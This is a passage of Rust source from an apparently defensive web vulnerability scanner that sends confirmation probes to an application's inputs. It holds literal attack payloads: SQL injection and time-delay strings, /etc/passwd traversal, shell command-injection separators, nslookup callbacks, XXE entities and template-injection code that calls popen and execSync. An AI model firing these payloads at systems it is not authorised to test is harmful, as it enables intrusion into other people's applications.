        &mut self,
        account: &AuditAccount,
        url: &str,
    ) -> Result<(&'a SessionRegistry, AccountLogin), UntestedReason> {
        let parsed = Url::parse(url).map_err(|_| UntestedReason::NotSent)?;
        let why = match (
            self.ctx.sessions,
            account_login(self.ctx.store, &account.name, &parsed),
        ) {
            (Some(sessions), Ok(Some(login))) => return Ok((sessions, login)),
            (_, Err(why @ NotUsable::Host)) => {
                self.refused = Some(format!("cannot act as {}: {why}", account.name));
                return Err(UntestedReason::NotSent);
            }
            (_, Err(why)) => why.to_string(),
            (_, Ok(None)) => "no enabled login names it".to_string(),
            (None, Ok(Some(_))) => "nothing keeps its session here".to_string(),
        };
        self.signed_out = Some(format!("cannot act as {}: {why}", account.name));
        Err(UntestedReason::SignInFailed)
    }

    async fn probe(
        &mut self,
        req: &AuditRequest,
        point: &InsertionPoint,
        value: &str,
    ) -> Option<Probe> {
        let injected = inject(req, point, value)?;
        self.send_testing(&injected, tested_slot(point.kind, &point.name))
            .await
    }

    /// Send `req`, in which `tested` is under test.
    pub(crate) async fn send_testing(
        &mut self,
        req: &AuditRequest,
        tested: Vec<Slot>,
    ) -> Option<Probe> {
        self.tested = tested;
        let probe = self.send(req).await;
        self.tested.clear();
        probe
    }

    async fn baseline(&mut self, req: &AuditRequest) -> Option<Baseline> {
        let first = self.send(req).await?;
        let second = self.send(req).await?;
        let refused = |probe: &Probe| {
            let location = probe.header("location").unwrap_or_default();
            baseline_refusal(&req.url, probe.status, location)
        };
        Some(Baseline {
            refusal: refused(&first).or_else(|| refused(&second)),
            rejected: [&first, &second]
                .iter()
                .any(|probe| matches!(probe.status, 400 | 422)),
            stable: similar(&first, "", &second, ""),
            slowest_ms: first.duration_ms.max(second.duration_ms),
            probe: first,
        })
    }
}

/// What a probe at this point must keep a session from filling.
fn tested_slot(kind: InsertionKind, name: &str) -> Vec<Slot> {
    match kind {
        InsertionKind::Header => vec![Slot::Header(name.to_string())],
        InsertionKind::Cookie => vec![Slot::Cookie(name.to_string())],
        InsertionKind::Query
        | InsertionKind::Form
        | InsertionKind::Json
        | InsertionKind::Xml
        | InsertionKind::PathSegment
        | InsertionKind::Multipart => Vec::new(),
    }
}

struct Found {
    confidence: Confidence,
    payload: String,
    evidence: Vec<String>,
    detail: String,
    exchanges: Vec<ProofExchange>,
}

/// The marker for `seed`: the same for as long as Penta runs, and random to anyone else.
pub(crate) fn canary(seed: &str) -> String {
    static KEY: LazyLock<String> = LazyLock::new(policy::generate_run_nonce);
    let digest = Sha256::digest(format!("{}{seed}", *KEY));
    format!("x{}", &hex::encode(digest)[..10])
}

/// Different for every run.
fn run_id() -> u128 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_nanos())
}

/// A callback a probe may cause, and what to report when it comes.
struct OastToken {
    token: String,
    check: CheckId,
    /// Index of the request probed.
    request: usize,
    /// The exchange of the request as it was.
    base: Option<i64>,
    point: InsertionPoint,
    payload: String,
    moved: Option<MovedFrom>,
}

/// The request a moved input makes, and what an issue says of the move.
#[derive(Clone)]
struct MovedFrom {
    req: AuditRequest,
    note: String,
}

/// Where the callbacks of an audit come to.
enum OastSource {
    Server(CallbackServer, ServerZone),
    Zone(String),
    Base(String),
}

impl OastSource {
    /// The one `cfg` names. A host under a zone shows a fetch as a lookup even when HTTP egress
    /// is blocked, so a zone goes first.
    fn of(cfg: &ActiveAuditConfig) -> Option<Self> {
        if let Some(server) = &cfg.oast_server
            && let Some(zone) = server.zone()
        {
            return Some(Self::Server(server.clone(), zone));
        }
        let zone = cfg
            .oast_dns_zone
            .as_deref()
            .map(|zone| zone.trim().trim_matches('.'))
            .filter(|zone| !zone.is_empty());
        match (zone, cfg.oast_callback_base.as_deref()) {
            (Some(zone), _) => Some(Self::Zone(zone.to_string())),
            (None, Some(base)) => Some(Self::Base(base.trim_end_matches('/').to_string())),
            (None, None) => None,
        }
    }

    /// An id nobody can guess, that no other payload has.
    fn id(&self) -> String {
        match self {
            Self::Server(_, zone) => zone.payload_id(),
            Self::Zone(_) | Self::Base(_) => generate_oast_identifier(),
        }
    }

    /// The host name of the payload `id`, where names are caught.
    fn host(&self, id: &str) -> Option<String> {
        match self {
            Self::Server(_, zone) => Some(zone.payload_host(id)),
            Self::Zone(zone) => Some(format!("{id}.{zone}")),
            Self::Base(_) => None,
        }
    }

    fn url(&self, id: &str) -> String {
        match self {
            Self::Base(base) => format!("{base}/{id}"),
            Self::Server(_, zone) => format!("http://{}/", zone.payload_host(id)),
            Self::Zone(zone) => format!("http://{id}.{zone}/"),
        }
    }

    fn server(&self) -> &str {
        match self {
            Self::Server(_, zone) => &zone.host,
            Self::Zone(_) | Self::Base(_) => "",
        }
    }
}

/// The callbacks an audit waits for.
struct OastWatch<'a> {
    source: Option<OastSource>,
    run: String,
    /// The requests audited, and the index of the one being probed.
    requests: &'a [AuditRequest],
    request: usize,
    /// The exchange of the request being probed as it was, and as whom it went.
    base: Option<i64>,
    role: Role,
    account: Option<&'a str>,
    tokens: Vec<OastToken>,
    /// The input being probed, when it was moved.
    moved: Option<MovedFrom>,
}

impl OastWatch<'_> {
    /// Write down that `token` is about to be sent and what its callback means, so that one that
    /// comes after this scan, or after a restart, still finds it. Not to be sent otherwise.
    fn expect(
        &mut self,
        store: &WorkspaceStore,
        token: &str,
        check: CheckId,
        point: &InsertionPoint,
        payload: &str,
    ) -> Result<(), StoreError> {
        let asked = &self.requests[self.request];
        let mut detail = self
            .moved
            .as_ref()
            .map_or_else(String::new, |moved| moved.note.clone());
        if let Some(account) = self.account {
            detail.push_str(&signed_in_as(account));
        }
        // What the input held may be a secret: it is not kept, here or in the payload.
        let bare = InsertionPoint {
            base_value: String::new(),
            ..point.clone()
        };
        let sent = payload.strip_prefix(&point.base_value).unwrap_or(payload);
        let tested = late::Tested {
            issue: AuditIssue::new(
                check,
                self.moved.as_ref().map_or(asked, |moved| &moved.req),
                bare,
                Found {
                    confidence: Confidence::Certain,
                    payload: sent.to_string(),
                    evidence: vec![token.to_string()],
                    detail,
                    exchanges: Vec::new(),
                },
            ),
            subjects: request_subjects(&asked.method, &asked.url, &asked.body),
            base: self.base,
            moved: self.moved.is_some(),
            role: (&self.role).into(),
        };
        store.add_oast_payloads(&[OastPayload {
            id: token.to_string(),
            created_at_ms: crate::now_ms(),
            server: self
                .source
                .as_ref()
                .map_or("", OastSource::server)
                .to_string(),
            run: self.run.clone(),
            probe_json: serde_json::to_string(&tested)?,
            settled: false,
        }])?;
        self.tokens.push(OastToken {
            token: token.to_string(),
            check,
            request: self.request,
            base: self.base,
            point: point.clone(),
            payload: payload.to_string(),
            moved: self.moved.clone(),
        });
        Ok(())
    }

    /// The probe of the token expected last went out in the exchange `traffic_id`.
    fn sent(&self, store: &WorkspaceStore, traffic_id: Option<i64>) {
        // History finds it by itself unless the input hides it (encoded, say).
        if let (Some(expected), Some(id)) = (self.tokens.last(), traffic_id) {
            let _ = store.link_oast_attempt(&expected.token, id);
        }
    }
}

/// Send a payload for every out-of-band check `point` is open to.
async fn out_of_band(
    scan: &mut Scan<'_, '_>,
    req: &AuditRequest,
    point: &InsertionPoint,
    oast: &mut OastWatch<'_>,
) {
    let store = scan.ctx.store;
    let Some(source) = &oast.source else {
        return;
    };
    let token = source.id();
    let url = source.url(&token);
    let mut probes: Vec<(String, CheckId, String)> = Vec::new();
    if point.kind != InsertionKind::Xml {
        for (before, after) in [("|", "|"), ("$(", ")"), ("&", "&")] {
            let lookup = source.id();
            if let Some(host) = source.host(&lookup) {
                let payload = format!("{}{before}nslookup {host}{after}", point.base_value);
                probes.push((lookup, CheckId::CommandInjection, payload));
            }
        }
    }
    let entity = with_external_entity(req, point, &url);
    let check = if entity.is_some() {
        CheckId::XxeFile
    } else {
        CheckId::OutOfBand
    };
    probes.push((token, check, url));
    for (token, check, payload) in probes {
        // A payload nobody would know again is not worth sending.
        if oast.expect(store, &token, check, point, &payload).is_err() {
            scan.missed = Some(UntestedReason::NotSent);
            if let Some(watch) = &mut scan.watch {
                watch.missed = Some(UntestedReason::NotSent);
            }
            return;
        }
        let probe = match (&entity, check) {
            (Some(attack), CheckId::XxeFile) => scan.send(attack).await,
            _ => scan.probe(req, point, &payload).await,
        };
        // A server busy calling back may leave the request itself unanswered.
        oast.sent(store, scan.exchange(probe.as_ref()));
    }
}

/// Run one check against one insertion point.
async fn run_check(
    scan: &mut Scan<'_, '_>,
    check: CheckId,
    cfg: &ActiveAuditConfig,
    req: &AuditRequest,
    point: &InsertionPoint,
    base: &Baseline,
    oast: &mut OastWatch<'_>,
) -> Option<Found> {
    let sigs = &*SIGNATURES;
    let v = &point.base_value;
    match check {
        CheckId::SqlError => sql_error_check(scan, req, point, base).await,
        CheckId::SqlBoolean => {
            if !base.stable {
                scan.nothing_to_compare(UntestedReason::Unstable);
                return None;
            }
            let pairs: [(&str, &str); 4] = [
                (" AND 7=7", " AND 7=8"),
                ("' AND '7'='7", "' AND '7'='8"),
                ("\" AND \"7\"=\"7", "\" AND \"7\"=\"8"),
                ("' AND 7=7-- -", "' AND 7=8-- -"),
            ];
            for (t, f) in pairs {
                let (tp, fp) = (format!("{v}{t}"), format!("{v}{f}"));
                let truthy = scan.probe(req, point, &tp).await?;
                if !similar(&truthy, &tp, &base.probe, "") {
                    continue;
                }
                let falsy = scan.probe(req, point, &fp).await?;
                if similar(&truthy, &tp, &falsy, &fp) {
                    continue;
                }
                // Confirm both outcomes repeat before reporting.
                let truthy2 = scan.probe(req, point, &tp).await?;
                let falsy2 = scan.probe(req, point, &fp).await?;
                if similar(&truthy2, &tp, &truthy, &tp) && similar(&falsy2, &fp, &falsy, &fp) {
                    return Some(Found {
                        confidence: Confidence::Firm,
                        payload: format!("{tp} / {fp}"),
                        evidence: Vec::new(),
                        detail: format!(
                            "A true condition returned the normal response ({} bytes, status {}); a false condition changed it ({} bytes, status {}), reproducibly.",
                            truthy.len_without(&tp),
                            truthy.status,
                            falsy.len_without(&fp),
                            falsy.status
                        ),
                        exchanges: vec![
                            ProofExchange::attack(falsy.traffic_id),
                            ProofExchange::control(truthy.traffic_id),
                            ProofExchange::repeat(falsy2.traffic_id),
                            ProofExchange::repeat(truthy2.traffic_id),
                        ],
                    });
                }
            }
            None
        }
        CheckId::SqlTime => {
            confirmed_delay(
                scan,
                cfg,
                req,
                point,
                base,
                &[
                    "' AND SLEEP({d})-- -",
                    " AND SLEEP({d})",
                    "' AND (SELECT 1 FROM PG_SLEEP({d}))::text='1",
                    "'||(SELECT PG_SLEEP({d}))||'",
                    "'; WAITFOR DELAY '0:0:{d}'-- -",
                    " WAITFOR DELAY '0:0:{d}'",
                ],
                "",
            )
            .await
        }
        CheckId::XssReflected => {
            let token = canary(&format!("xss{}{}", req.url, point.name));
            let tag = format!("<{token}x>");
            let payload = format!("{v}{tag}");
            let probe = scan.probe(req, point, &payload).await?;
            if probe.is_html() && probe.body.contains(&tag) {
                return Some(Found {
                    confidence: Confidence::Firm,
                    payload,
                    evidence: vec![tag],
                    detail: "An arbitrary HTML tag sent in this parameter is returned unencoded in an HTML response.".into(),
                    exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                });
            }
            let script_break = format!("'\"-{token}-\"'");
            let payload = format!("{v}{script_break}");
            let probe = scan.probe(req, point, &payload).await?;
            if probe.is_html()
                && probe.body.contains(&script_break)
                && script_context(&probe.body, &script_break)
            {
                return Some(Found {
                    confidence: Confidence::Tentative,
                    payload,
                    evidence: vec![script_break],
                    detail: "Quote characters are reflected unescaped inside a <script> block."
                        .into(),
                    exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                });
            }
            None
        }
        CheckId::PathTraversal => {
            let looks_like_file = point.kind == InsertionKind::PathSegment
                || v.contains(['.', '/', '\\'])
                || [
                    "file", "path", "page", "doc", "template", "include", "dir", "download", "img",
                    "image", "load", "name", "folder",
                ]
                .iter()
                .any(|hint| point.name.to_ascii_lowercase().contains(hint));
            if !looks_like_file && cfg.strategy != AuditStrategy::Thorough {
                return None;
            }
            let payloads = [
                "../../../../../../../../../../etc/passwd",
                "....//....//....//....//....//....//etc/passwd",
                "/etc/passwd",
                "..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
                "..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
                "C:\\Windows\\win.ini",
            ];
            for payload in payloads {
                let probe = scan.probe(req, point, payload).await?;
                for re in [&sigs.unix_passwd, &sigs.win_ini] {
                    if let Some(m) = re.find(&probe.body)
                        && !re.is_match(&base.probe.body)
                    {
                        return Some(Found {
                            confidence: Confidence::Certain,
                            payload: payload.to_string(),
                            evidence: vec![m.as_str().to_string()],
                            detail: "The response contains the content of a well-known operating system file.".into(),
                            exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                        });
                    }
                }
            }
            None
        }
        CheckId::CommandInjection => {
            // The marker only appears if the shell evaluated the arithmetic.
            let word = canary(&format!("cmd{}{}", req.url, point.name));
            let expected = format!("{word}1337");
            let command = format!("echo {word}$((7*191))");
            for sep in [";", "|", "&&", "\n", "$(", "`"] {
                let payload = match sep {
                    "$(" => format!("{v}$({command})"),
                    "`" => format!("{v}`{command}`"),
                    _ => format!("{v}{sep}{command}{sep}"),
                };
                // A header cannot hold a line break; the other payloads still can run in one.
                if inject(req, point, &payload).is_none() {
                    continue;
                }
                let probe = scan.probe(req, point, &payload).await?;
                if probe.body.contains(&expected) && !base.probe.body.contains(&expected) {
                    return Some(Found {
                        confidence: Confidence::Certain,
                        payload,
                        evidence: vec![expected],
                        detail: "A shell arithmetic expression sent in this parameter was evaluated and its result returned.".into(),
                        exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                    });
                }
            }
            if cfg.strategy == AuditStrategy::Fast {
                return None;
            }
            let delay = cfg.time_delay_secs.clamp(2, 20);
            let threshold = base.slowest_ms + delay * 1000 * 9 / 10;
            for template in [
                ";sleep {d};",
                "|sleep {d}|",
                "$(sleep {d})",
                "&ping -n {n} 127.0.0.1&",
            ] {
                let render = |d: u64| {
                    template
                        .replace("{d}", &d.to_string())
                        .replace("{n}", &(d + 1).to_string())
                };
                let slow = format!("{v}{}", render(delay));
                let probe = scan.probe(req, point, &slow).await?;
                if scan.untimed(&[&probe]) {
                    return None;
                }
                if probe.duration_ms < threshold {
                    continue;
                }
                let control = scan.probe(req, point, &format!("{v}{}", render(0))).await?;
                if scan.untimed(&[&control]) {
                    return None;
                }
                if control.duration_ms < threshold {
                    return Some(Found {
                        confidence: Confidence::Firm,
                        payload: slow,
                        evidence: Vec::new(),
                        detail: format!(
                            "A {delay}s sleep command took {} ms; a 0s sleep took {} ms.",
                            probe.duration_ms, control.duration_ms
                        ),
                        exchanges: vec![
                            ProofExchange::attack(probe.traffic_id),
                            ProofExchange::control(control.traffic_id),
                        ],
                    });
                }
            }
            None
        }
        CheckId::TemplateInjection => {
            let expected = "1337";
            if !base.probe.body.contains(expected) {
                for template in [
                    "{{7*191}}",
                    "${7*191}",
                    "<%= 7*191 %>",
                    "#{7*191}",
                    "${{7*191}}",
                ] {
                    let payload = format!("{v}{template}");
                    let probe = scan.probe(req, point, &payload).await?;
                    if probe.body.contains(expected) {
                        return Some(Found {
                            confidence: Confidence::Firm,
                            payload,
                            evidence: vec![expected.to_string()],
                            detail: "A template expression sent in this parameter was evaluated by the server.".into(),
                            exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                        });
                    }
                }
            }
            // Error-based: a syntax polyglot that breaks every common engine's parser.
            let payload = format!("{v}${{{{<%[%'\"}}}}%\\.");
            let probe = scan.probe(req, point, &payload).await?;
            if let Some(m) = SIGNATURES
                .template_errors
                .iter()
                .filter(|re| !re.is_match(&base.probe.body))
                .find_map(|re| re.find(&probe.body))
            {
                return Some(Found {
                    confidence: Confidence::Firm,
                    payload,
                    evidence: vec![m.as_str().to_string()],
                    detail: "Template syntax sent in this parameter made the server report a template engine parse error, so the value is compiled as a template.".into(),
                    exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                });
            }
            if cfg.strategy == AuditStrategy::Fast {
                return None;
            }
            // Blind: engine-specific sleeps, confirmed against the same expression with 0s.
            confirmed_delay(
                scan,
                cfg,
                req,
                point,
                base,
                &[
                    "{{cycler.__init__.__globals__.os.popen('sleep {d}').read()}}",
                    "${__import__('time').sleep({d})}",
                    "<%= sleep({d}) %>",
                    "{{['sleep {d}']|filter('system')}}",
                    "${\"freemarker.template.utility.Execute\"?new()(\"sleep {d}\")}",
                    "{system('sleep {d}')}",
                    "<%= global.process.mainModule.require('child_process').execSync('sleep {d}') %>",
                    "#{T(java.lang.Thread).sleep({d}000)}",
                ],
                "Blind template injection: ",
            )
            .await
        }
        CheckId::OpenRedirect => {
            let lower = point.name.to_ascii_lowercase();
            let redirect_like = v.starts_with("http")
                || v.starts_with('/')
                || [
                    "url", "redirect", "next", "return", "dest", "continue", "goto", "target",
                    "callback", "forward",
                ]
                .iter()
                .any(|hint| lower.contains(hint));
            if !redirect_like {
                return None;
            }
            let host = format!(
                "{}.invalid",
                canary(&format!("redirect{}{}", req.url, point.name))
            );
            for payload in [format!("https://{host}/"), format!("//{host}/")] {
                let probe = scan.probe(req, point, &payload).await?;
                let location = probe.header("location").unwrap_or("");
                let meta = probe.body.contains(&host)
                    && probe
                        .body
                        .to_ascii_lowercase()
                        .contains("http-equiv=\"refresh\"");
                if ((300..400).contains(&probe.status)
                    && location.trim_start().starts_with(&payload))
                    || meta
                {
                    return Some(Found {
                        confidence: Confidence::Firm,
                        evidence: vec![if meta { host } else { location.to_string() }],
                        payload,
                        detail: "The application redirects to an arbitrary external host taken from this parameter.".into(),
                        exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                    });
                }
            }
            None
        }
        CheckId::HeaderInjection => {
            if matches!(
                point.kind,
                InsertionKind::Header
                    | InsertionKind::Cookie
                    | InsertionKind::Json
                    | InsertionKind::Xml
            ) {
                return None;
            }
            let token = canary(&format!("crlf{}{}", req.url, point.name));
            let payload = format!("{v}\r\n{token}: {token}");
            let probe = scan.probe(req, point, &payload).await?;
            if probe.header(&token).is_some_and(|h| h.contains(&token)) {
                return Some(Found {
                    confidence: Confidence::Certain,
                    payload,
                    evidence: vec![format!("{token}: {token}")],
                    detail: "Line breaks sent in this parameter create a new response header."
                        .into(),
                    exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                });
            }
            None
        }
        CheckId::XxeFile => {
            if point.kind != InsertionKind::Xml {
                return None;
            }
            let attack = with_external_entity(req, point, "file:///etc/passwd")?;
            let probe = scan.send(&attack).await?;
            if let Some(m) = sigs.unix_passwd.find(&probe.body) {
                return Some(Found {
                    confidence: Confidence::Certain,
                    payload: "<!ENTITY x SYSTEM \"file:///etc/passwd\">".into(),
                    evidence: vec![m.as_str().to_string()],
                    detail: "An external entity declared in the XML body was resolved and its file content returned.".into(),
                    exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                });
            }
            None
        }
        CheckId::CachePoisoning | CheckId::Custom => None,
        CheckId::OutOfBand => {
            out_of_band(scan, req, point, oast).await;
            None
        }
    }
}

/// Break the query with a quote, then close it: an injection when only the first is an error and
/// both repeat. A syntax error the closed quote causes too is a lead ([`is_sql_lead`]), and a
/// value the database could not convert is nothing: a bound parameter does that.
async fn sql_error_check(
    scan: &mut Scan<'_, '_>,
    req: &AuditRequest,
    point: &InsertionPoint,
    base: &Baseline,
) -> Option<Found> {
    let v = &point.base_value;
    let error_in = |probe: &Probe| sql_error::find(&probe.body, &base.probe.body);
    let mut lead = None;
    for (open, closed) in [("'", "''"), ("\"", "\"\""), ("')", "'')"), ("\\", "\\\\")] {
        let (open, closed) = (format!("{v}{open}"), format!("{v}{closed}"));
        // Without an answer the point is listed as not tested; a lead already seen still counts.
        let Some(attack) = scan.probe(req, point, &open).await else {
            break;
        };
        let Some((kind, text)) = error_in(&attack) else {
            continue;
        };
        if kind == SqlErrorKind::Conversion {
            continue;
        }
        let Some(control) = scan.probe(req, point, &closed).await else {
            break;
        };
        let control_failed = error_in(&control).is_some();
        if control_failed && (kind != SqlErrorKind::Syntax || lead.is_some()) {
            continue;
        }
        let Some(again) = scan.probe(req, point, &open).await else {
            break;
        };
        if error_in(&again).is_none_or(|(again, _)| again != kind) {
            continue;
        }
        let mut exchanges = vec![
            ProofExchange::attack(attack.traffic_id),
            ProofExchange::control(control.traffic_id),
            ProofExchange::repeat(again.traffic_id),
        ];
        if control_failed {
            lead = Some(Found {
                confidence: Confidence::Tentative,
                payload: open,
                evidence: vec![text],
                detail: format!(
                    "A quote in this input makes the database report a syntax error, and so does `{closed}`, where the quote is closed."
                ),
                exchanges,
            });
            continue;
        }
        let Some(control_again) = scan.probe(req, point, &closed).await else {
            break;
        };
        if error_in(&control_again).is_some() {
            continue;
        }
        exchanges.push(ProofExchange::repeat(control_again.traffic_id));
        return Some(Found {
            confidence: Confidence::Firm,
            payload: open,
            evidence: vec![text],
            detail: format!(
                "A quote in this input makes the database report an error, and `{closed}`, where the quote is closed, does not. Both repeat."
            ),
            exchanges,
        });
    }
    lead
}

/// Try each template (`{d}` = delay seconds) appended to the value; report the first whose delay
/// shows twice while the same template with 0 does not.
#[allow(clippy::too_many_arguments)]
async fn confirmed_delay(
    scan: &mut Scan<'_, '_>,
    cfg: &ActiveAuditConfig,
    req: &AuditRequest,
    point: &InsertionPoint,
    base: &Baseline,
    templates: &[&str],
    detail_prefix: &str,
) -> Option<Found> {
    let v = &point.base_value;
    let delay = cfg.time_delay_secs.clamp(2, 20);
    let threshold = base.slowest_ms + delay * 1000 * 9 / 10;
    for template in templates {
        let slow = format!("{v}{}", template.replace("{d}", &delay.to_string()));
        let probe = scan.probe(req, point, &slow).await?;
        if scan.untimed(&[&probe]) {
            return None;
        }
        if probe.duration_ms < threshold {
            continue;
        }
        let quick = format!("{v}{}", template.replace("{d}", "0"));
        let control = scan.probe(req, point, &quick).await?;
        let again = scan.probe(req, point, &slow).await?;
        if scan.untimed(&[&control, &again]) {
            return None;
        }
        if control.duration_ms < threshold && again.duration_ms >= threshold {
            return Some(Found {
                confidence: Confidence::Firm,
                payload: slow,
                evidence: Vec::new(),
                detail: format!(
                    "{detail_prefix}A {delay}s delay instruction took {} ms and {} ms; the same instruction with 0s took {} ms (baseline up to {} ms).",
                    probe.duration_ms, again.duration_ms, control.duration_ms, base.slowest_ms
                ),
                exchanges: vec![
                    ProofExchange::attack(probe.traffic_id),
                    ProofExchange::control(control.traffic_id),
                    ProofExchange::repeat(again.traffic_id),
                ],
            });
        }
    }
    None
}

/// Headers caches commonly leave out of the key that apps use to build absolute URLs.
const UNKEYED_HEADERS: [&str; 5] = [
    "X-Forwarded-Host",
    "X-Host",
    "X-Forwarded-Server",
    "X-Original-Host",
    "Forwarded",
];

/// Query parameters caches commonly strip from the key.
const UNKEYED_PARAMS: [&str; 3] = ["utm_content", "utm_source", "fbclid"];

/// Request-level cache poisoning probe. Each candidate input gets its own cache-buster so a
/// poisoned entry is never one real users get: send the input with a canary; if it is reflected,
/// request the same busted URL without it. The canary coming back proves the response was
/// cached with the unkeyed input.
async fn cache_poisoning(
    scan: &mut Scan<'_, '_>,
    req: &AuditRequest,
) -> Option<(Found, InsertionPoint)> {
    if !req.method.eq_ignore_ascii_case("GET") {
        return None;
    }
    // Fresh cache keys and tokens per run, so a response cached by an earlier run cannot
    // confirm this one.
    let run = run_id();
    let buster = canary(&format!("cb{run}"));
    let busted = |tag: &str, extra: Option<(&str, &str)>| -> Option<String> {
        let mut url = Url::parse(&req.url).ok()?;
        {
            let mut pairs = url.query_pairs_mut();
            pairs.append_pair(&buster, &canary(&format!("cb{run}{}{tag}", req.url)));
            if let Some((k, v)) = extra {
                pairs.append_pair(k, v);
            }
        }
        Some(url.into())
    };
    let mut candidates: Vec<(InsertionKind, &str)> = UNKEYED_HEADERS
        .iter()
        .map(|h| (InsertionKind::Header, *h))
        .collect();
    candidates.extend(UNKEYED_PARAMS.iter().map(|p| (InsertionKind::Query, *p)));
    for (kind, name) in candidates {
        let token = canary(&format!("cp{run}{}{name}", req.url));
        let host = format!("{token}.example");
        let mut poisoned = req.clone();
        let (value, clean_url) = match kind {
            InsertionKind::Header => {
                let value = if name == "Forwarded" {
                    format!("host={host}")
                } else {
                    host.clone()
                };
                poisoned.url = busted(name, None)?;
                poisoned.headers.set(name, value.clone());
                (value, poisoned.url.clone())
            }
            _ => {
                poisoned.url = busted(name, Some((name, &host)))?;
                (host.clone(), busted(name, None)?)
            }
        };
        let probe = scan
            .send_testing(&poisoned, tested_slot(kind, name))
            .await?;
        let reflected = |p: &Probe| {
            p.body.contains(&token) || p.headers.iter().any(|(_, v)| v.contains(&token))
        };
        if !reflected(&probe) {
            continue;
        }
        let clean = AuditRequest {
            url: clean_url,
            ..req.clone()
        };
        // What a visitor gets from the cache, so without the login.
        scan.anonymous = true;
        let hit = scan.send(&clean).await;
        scan.anonymous = false;
        let hit = hit?;
        if !reflected(&hit) {
            continue;
        }
        let cache_headers: Vec<String> = [
            "age",
            "x-cache",
            "cf-cache-status",
            "x-cache-status",
            "cache-control",
        ]
        .iter()
        .filter_map(|h| hit.header(h).map(|v| format!("{h}: {v}")))
        .collect();
        let point = InsertionPoint {
            kind,
            name: name.to_string(),
            base_value: String::new(),
            position: 0,
        };
        return Some((
            Found {
                confidence: Confidence::Certain,
                payload: format!("{name}: {value}"),
                evidence: std::iter::once(token).chain(cache_headers).collect(),
                detail: format!(
                    "{name} is not part of the cache key: a response built with it was cached, and a later request for {} without it got the injected value back. An attacker can serve that response to every visitor of the URL.",
                    clean.url
                ),
                // The visitor's request is the attack's effect; nothing here is a control.
                exchanges: vec![
                    ProofExchange::attack(probe.traffic_id),
                    ProofExchange::attack(hit.traffic_id),
                ],
            },
            point,
        ));
    }
    None
}

/// Counts the unproven low and info alerts of a run by what makes two of them the same: the
/// origin, the check, the input's name whatever the page, and a custom check's evidence.
struct Noise {
    max: usize,
    seen: BTreeMap<Alert, usize>,
}

/// What two alerts of one kind share.
#[derive(PartialEq, Eq, PartialOrd, Ord)]
struct Alert {
    origin: String,
    class: String,
    severity: String,
    kind: InsertionKind,
    parameter: String,
    evidence: Vec<String>,
}

impl Noise {
    /// The origin and input `issue` repeats past the limit, when it is only to be counted.
    fn folds(&mut self, store: &WorkspaceStore, issue: &AuditIssue) -> Option<(String, String)> {
        // A proven or a graver issue is always reported.
        if self.max == 0
            || issue.confidence == Confidence::Certain
            || !["low", "info"]
                .iter()
                .any(|low| issue.severity.eq_ignore_ascii_case(low))
        {
            return None;
        }
        let url = Url::parse(&issue.url).ok()?;
        let origin = url.origin().ascii_serialization();
        // A request-level check names its input after the page.
        let parameter = if url.path() == "/" {
            issue.insertion_point.name.clone()
        } else {
            issue.insertion_point.name.replace(url.path(), "{path}")
        };
        // A built-in check's evidence carries a marker of its own on every page.
        let evidence = if issue.custom_id.is_some() {
            issue.evidence.clone()
        } else {
            Vec::new()
        };
        let seen = self
            .seen
            .entry(Alert {
                origin: origin.clone(),
                class: issue.class(),
                severity: issue.severity.clone(),
                kind: issue.insertion_point.kind,
                parameter: parameter.clone(),
                evidence,
            })
            .or_default();
        *seen += 1;
        // One the workspace already holds is told it was seen again.
        let known = || {
            let (_, fingerprint) = fingerprint_of(issue)?;
            store.find_finding_by_fingerprint(&fingerprint).ok()?
        };
        (*seen > self.max && known().is_none()).then_some((origin, parameter))
    }
}

/// The asset and fingerprint `issue` is stored under.
fn fingerprint_of(issue: &AuditIssue) -> Option<(String, String)> {
    let parsed = Url::parse(&issue.url).ok()?;
    let asset = parsed.host_str().unwrap_or_default().to_string();
    let fingerprint = parameter_fingerprint(
        &issue.class(),
        &finding_origin(&issue.url),
        &format!("{} {}", issue.method, parsed.path()),
        &issue.insertion_point.name,
    );
    Some((asset, fingerprint))
}

/// What an issue says of the account it was found as.
fn signed_in_as(account: &str) -> String {
    format!(" Found signed in as {account}.")
}

/// What became of an issue.
struct Emitted {
    finding: Option<String>,
    /// Nothing of it is left to store: the finding and its evidence are, or it is only counted.
    settled: bool,
}

/// [`emit`] for an issue that is not stored again later: its finding.
fn emit_issue(
    ctx: AttackContext<'_>,
    on_event: &mut impl FnMut(AuditEvent),
    report: &mut AuditReport,
    noise: &mut Noise,
    issue: AuditIssue,
    account: Option<&AuditAccount>,
) -> Option<String> {
    emit(ctx, on_event, report, noise, issue, account).finding
}

/// Store and announce `issue`, or count it when it is one repeat too many.
fn emit(
    ctx: AttackContext<'_>,
    on_event: &mut impl FnMut(AuditEvent),
    report: &mut AuditReport,
    noise: &mut Noise,
    mut issue: AuditIssue,
    account: Option<&AuditAccount>,
) -> Emitted {
    if let Some((origin, parameter)) = noise.folds(ctx.store, &issue) {
        match report
            .folded
            .iter_mut()
            .find(|f| f.title == issue.title && f.origin == origin && f.parameter == parameter)
        {
            Some(folded) => folded.count += 1,
            None => report.folded.push(FoldedAlert {
                title: issue.title,
                origin,
                parameter,
                count: 1,
            }),
        }
        return Emitted {
            finding: None,
            settled: true,
        };
    }
    if let Some(account) = account {
        issue.detail.push_str(&signed_in_as(&account.name));
    }
    let stored = persist(ctx.store, &issue);
    issue.finding_id = stored.as_ref().map(|(id, _)| id.clone());
    let settled = matches!(&stored, Some((_, Ok(()))));
    on_event(AuditEvent::Issue {
        issue: Box::new(issue.clone()),
    });
    if let Some((finding_id, Err(err))) = stored {
        on_event(AuditEvent::EvidenceNotStored {
            finding_id,
            reason: err.to_string(),
        });
    }
    let finding = issue.finding_id.clone();
    report.issues.push(issue);
    Emitted { finding, settled }
}

fn scope_of(tpl: &AuditTemplate) -> ActiveScope {
    tpl.active.as_ref().map(|a| a.scope).unwrap_or_default()
}

